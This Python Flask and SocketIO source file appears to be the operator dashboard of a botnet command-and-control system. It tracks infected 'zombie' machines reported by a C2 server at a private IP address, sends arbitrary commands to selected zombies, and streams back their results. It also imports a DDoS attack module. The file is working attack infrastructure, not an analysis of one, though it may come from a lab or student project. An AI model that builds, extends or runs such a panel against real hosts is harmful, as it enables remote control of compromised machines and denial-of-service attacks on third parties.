from flask import Flask, render_template, request, jsonify
from flask_socketio import SocketIO, emit
import requests
import threading
import time

from client.modules.ddos import DDoSAttack

app = Flask(__name__)
socketio = SocketIO(app, cors_allowed_origins="*")
SERVER_URL = "http://172.20.10.2:8000"

# Dictionary to store zombie information
zombies = {}
zombies_lock = threading.Lock()  # Lock to handle concurrency

@app.route('/')
def dashboard():
    with zombies_lock:
        return render_template('dashboard.html', zombies=zombies, time=time)

@app.route('/command', methods=['POST'])
def send_command():
    data = request.get_json()
    zombie_ids = data.get("zombie_ids", [])
    command = data.get("command", "")

    responses = []
    for zombie_id in zombie_ids:
        if zombie_id in zombies:
            try:
                response = requests.post(
                    f"{SERVER_URL}/send_command/{zombie_id}",
                    json={"command": command},
                    timeout=5
                )
                if response.status_code == 200:
                    responses.append(f"Response from {zombie_id}: {response.json().get('status', 'Command executed')}")
                else:
                    responses.append(f"Error from {zombie_id}: {response.status_code}")
            except requests.ConnectionError:
                responses.append(f"Error: Could not reach the server for {zombie_id}.")
        else:
            responses.append(f"Error: Zombie {zombie_id} not found.")

    return jsonify({"responses": responses})

@socketio.on('send_command')
def handle_send_command(data):
    zombie_ids = data.get("zombie_ids", [])
    command = data.get("command", "").strip()  # Nettoyage de la commande

    print(f"[DEBUG] Commande brute avant envoi : {command}")  # Afficher la commande brute

    responses = {}
    for zombie_id in zombie_ids:
        if zombie_id in zombies:
            try:
                response = requests.post(
                    f"{SERVER_URL}/send_command/{zombie_id}",
                    json={"command": command},
                    timeout=5
                )
                print(f"[DEBUG] Réponse du zombie {zombie_id} : {response.text}")  # Afficher la réponse brute
                if response.status_code == 200:
                    responses[zombie_id] = response.json().get("status", "Command executed")
                else:
                    responses[zombie_id] = f"Error: {response.status_code}"
            except requests.ConnectionError:
                responses[zombie_id] = f"Error: Could not reach the server for {zombie_id}."
        else:
            responses[zombie_id] = f"Error: Zombie {zombie_id} not found."

    print(f"[DEBUG] Réponses finales : {responses}")
    emit('command_response', responses)


@socketio.on('connect')
def handle_connect():
    print("WebSocket client connected")
    # Lorsqu'un client se connecte, envoyer immédiatement la liste actuelle des zombies
    with zombies_lock:
        socketio.emit('update_zombies', zombies)

@socketio.on('disconnect')
def handle_disconnect():
    print("WebSocket client disconnected")

# Function to refresh zombies list periodically
def refresh_zombies():
    while True:
        try:
            response = requests.get(f"{SERVER_URL}/zombies", timeout=5)
            if response.status_code == 200:
                new_zombies = response.json()
                if isinstance(new_zombies, dict):
                    with zombies_lock:
                        zombies.clear()
                        zombies.update(new_zombies)
                    print("Zombies connectés:", zombies)
                    socketio.emit('update_zombies', new_zombies)  # Émettre les mises à jour des zombies à tous les clients connectés
                else:
                    print("Données de zombies au format inattendu")
            else:
                print("Erreur lors de la récupération des zombies", response.status_code)
        except requests.ConnectionError:
            print("Erreur de connexion au serveur")
        time.sleep(10)

@socketio.on('update_result')
def handle_update_result(data):
    # Envoyer le résultat de la commande reçue au client
    socketio.emit('command_response', {
        data['zombie_id']: data['result']
    })

if __name__ == "__main__":
    threading.Thread(target=refresh_zombies, daemon=True).start()
    socketio.run(app, host="0.0.0.0", port=8501, debug=True, allow_unsafe_werkzeug=True)
